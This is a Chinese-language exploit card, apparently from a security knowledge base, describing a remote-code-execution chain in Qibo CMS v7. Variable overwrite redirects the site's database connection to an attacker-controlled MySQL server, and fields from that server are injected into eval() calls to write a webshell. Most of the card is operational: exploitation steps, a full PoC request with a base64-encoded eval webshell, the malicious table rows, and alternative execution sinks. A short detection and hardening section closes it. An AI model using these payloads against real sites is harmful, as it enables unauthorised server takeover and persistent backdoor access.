---
id: web-php-rce-qibo-cms-variable-overwrite-eval-db-webshell
title: 齐博 CMS v7 变量覆盖改数据库连接参数指向攻击者 MySQL：jf.php 对表字段 eval 注入写 WebShell
type: scenario
domain: web
path: web/php/rce
technique: qibo-cms-variable-overwrite-malicious-mysql-eval-webshell
aliases:
- 齐博 CMS getshell
- qibo_v7 变量覆盖
- jf.php eval 注入
- 变量覆盖改数据库配置
- 自建 MySQL 恶意表 eval
- qb_jfabout qb_jfsort
tags:
- php
- cms
- qibo
- variable-overwrite
- variable-variables
- eval
- mysql
- rce
- webshell
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V826
  verified_at: '2026-11-15T19:05:09+08:00'
  notes: 已对照原文与本地图 06 核对：common.inc.php 的 $$_key 覆盖过滤 ^\_[A-Z]+、fujsarticle.php 的 $FileName write_file 固定单引号模板（无法逃逸，跳过合理）、jf.php 两条 eval 及 qb_jfabout title/content 注入 "+$_GET[a]($_GET[b]);+"、dbuser/dbpw/dbhost/dbname/pre 覆盖、assert+base64 写 hack.php 的 PoC 均与原文一致；原文未给受影响版本（仅 qibo_v7），未标版本。7 张 b3logfile 外链图未采集（本地仅 img/06.png），相关代码块按正文核对；原文未提供最终写马成功截图，assert 字符串求值依赖 PHP<8 且 zend.assertions=1，PoC 未本机复现，confidence 已标 medium。
---

## 一句话结论

齐博 CMS（qibo_v7）`inc/common.inc.php` 用 `foreach($_POST/$_GET as $_key=>$_value){ $$_key = ... }` 做无白名单变量覆盖，攻击者可在请求里覆盖 `$dbuser/$dbpw/$dbhost/$dbname/$pre` 等数据库连接参数，让 `do/jf.php` 连到自己搭建的 MySQL；该页面把 `qb_jfabout` 表的 `title`/`content` 直接拼进 `eval("\$rs2[title]=\"...\";")`，攻击者在自己库里插入 `"+$_GET[a]($_GET[b]);+"` 闭合引号执行任意函数（如 `assert('${file_put_contents(...)}')`），最终在目标目录写入 WebShell。

## 原理

- **变量覆盖入口**：`common.inc.php`（被 `global.php` 引入）对 `$_POST`、`$_GET` 遍历，键名不匹配 `^\_[A-Z]+` 时执行 `$$_key = $value`。请求参数名即变量名，`dbhost/dbuser/dbpw/dbname/pre` 等配置全局变量在建连前被整体替换；`_POST` 这类下划线大写已被过滤，但不影响小写配置名。
- **为什么能连攻击者数据库**：`do/jf.php` 引入 `global.php` 后，数据库连接使用这些全局配置变量；覆盖后应用会按攻击者指定的地址、账号、库名建连并查询 `{$pre}jfsort`、`{$pre}jfabout` 两张表。攻击者因此完全控制了查询返回的字段内容。
- **为什么字段内容会被执行**：`jf.php` 对每一行执行 `eval("\$rs2[title]=\"$rs2[title]\";")`（content 同理），把数据库字段原样插入双引号模板再求值。字段值以 `"` 开头即闭合模板中的字符串，`;` 结束语句，后续 `$_GET[a]($_GET[b])` 作为独立语句执行；首尾的 `+` 用于保持剩余表达式语法合法。
- **为什么写马**：`$_GET[b]` 传入 `${file_put_contents(base64_decode('aGFjay5waHA='),base64_decode('...'))}`。当 `a=assert` 且环境允许 assert 字符串求值（PHP 8 之前、`zend.assertions=1`）时，字符串内的 `${...}` 作为 PHP 代码被求值，`file_put_contents` 落盘 `hack.php`（内容 `<?php @eval($_POST['hack']);?>`）。
- 同类页面还有 `fujsarticle.php`：变量覆盖改 `$FileName` 可把 `write_file` 的输出路径指到任意位置，但模板固定为 `$show=stripslashes('...')`，无法逃逸成代码，仅能写固定结构文件/覆盖配置，属未打通半链，本卡不展开。

## 触发条件

- 目标为齐博 CMS（qibo_v7，URL 形如 `/do/jf.php`、`/inc/common.inc.php`）。
- `common.inc.php` 的 `$$key` 覆盖逻辑未被移除，且 `do/jf.php` 可未授权访问（本案例为前台页面）。
- 攻击者拥有一个目标服务器可达的 MySQL 服务，可远程建库、建表、授权；目标 PHP 可出网连接该库。
- 目标 PHP < 8 且 `zend.assertions=1`（使用 `a=assert` 的写法时）；否则改用其他可调函数作为 sink 或直接写入可用代码。

## 利用步骤

1. 识别齐博 CMS 指纹：访问 `/do/jf.php`、`/inc/common.inc.php` 等路径，确认存在变量覆盖代码。
2. 在自有 MySQL 上建库，建表 `qb_jfsort`（字段 id/fid/name/list）与 `qb_jfabout`（字段 id/fid/list/title/content），`title` 与 `content` 均填 `"+$_GET[a]($_GET[b]);+"`。
3. 给远程账号授权，确保目标服务器可连入。
4. 向目标发送：
   `/do/jf.php?dbuser=<攻击者库用户>&dbpw=<密码>&dbhost=<攻击者IP>&dbname=<库名>&pre=qb_&dbcharset=gbk&submit=123&a=assert&b=${file_put_contents(base64_decode('aGFjay5waHA='),base64_decode('PD9waHAgQGV2YWwoJyRfUE9TVFtoYWNrXScpOz8+'))}`
5. 覆盖生效后 jf.php 连接恶意库、取出恶意行并 eval，当前目录生成 `hack.php`；用蚁剑以密码 `hack` 连接。

## PoC

```text
GET /do/jf.php?dbuser=evil&dbpw=evilpass&dbhost=<attacker-ip>&dbname=evil&pre=qb_&dbcharset=gbk&submit=123&a=assert&b=${file_put_contents(base64_decode('aGFjay5waHA='),base64_decode('PD9waHAgQGV2YWwoJyRfUE9TVFtoYWNrXScpOz8+'))}
```

解码：`aGFjay5waHA=` = `hack.php`；`PD9waHAgQGV2YWwoJyRfUE9TVFtoYWNrXScpOz8+` = `<?php @eval($_POST['hack']);?>`。

恶意库表数据（title 与 content 同值）：

```text
表 qb_jfsort:  id=1, fid=1, name=1, list=1
表 qb_jfabout: id=1, fid=1, list=1, title="+$_GET[a]($_GET[b]);+, content="+$_GET[a]($_GET[b]);+
```

## 变体与关联

- 变量覆盖可覆盖任意全局变量：改 `$FileName` 走 `fujsarticle.php` 的 `write_file` 任意路径写（内容受单引号模板限制，未打通为代码执行）；也可覆盖其它业务变量做逻辑绕过。
- sink 替换：`a` 不限于 `assert`，在支持 assert 字符串求值的 PHP 版本外，可寻找 `create_function`、`preg_replace /e` 等能执行字符串函数的入口；也可把完整 PHP 语句闭合引号后写进字段（受双引号模板和单行约束）。
- 关联卡片：beescms `extract($_POST)` 覆盖 `$_SESSION` 登录绕过、`$config` 变量变量覆盖鉴权绕过——同属 PHP 变量覆盖大类，但本卡走向数据库连接参数重定向 + 数据字段 eval，利用链不同。

## 检测与防御

- 代码层：删除 `$$key` 动态变量赋值，改为显式白名单读取参数；数据库连接参数只从配置文件加载，且建连之后不接受请求变量影响。
- 检测：请求出现 `dbhost`、`dbuser`、`dbpw`、`dbname`、`pre` 等配置变量名参数；`jf.php` 请求携带 `assert`、`create_function`、`${` 等特征；Web 进程产生对非常规 MySQL 地址的外连。
- 加固：数据库账号最小权限；限制 Web 服务器出网；移除/鉴权保护 `do/*.php` 前台入口；升级或修补齐博 CMS 的相关文件。
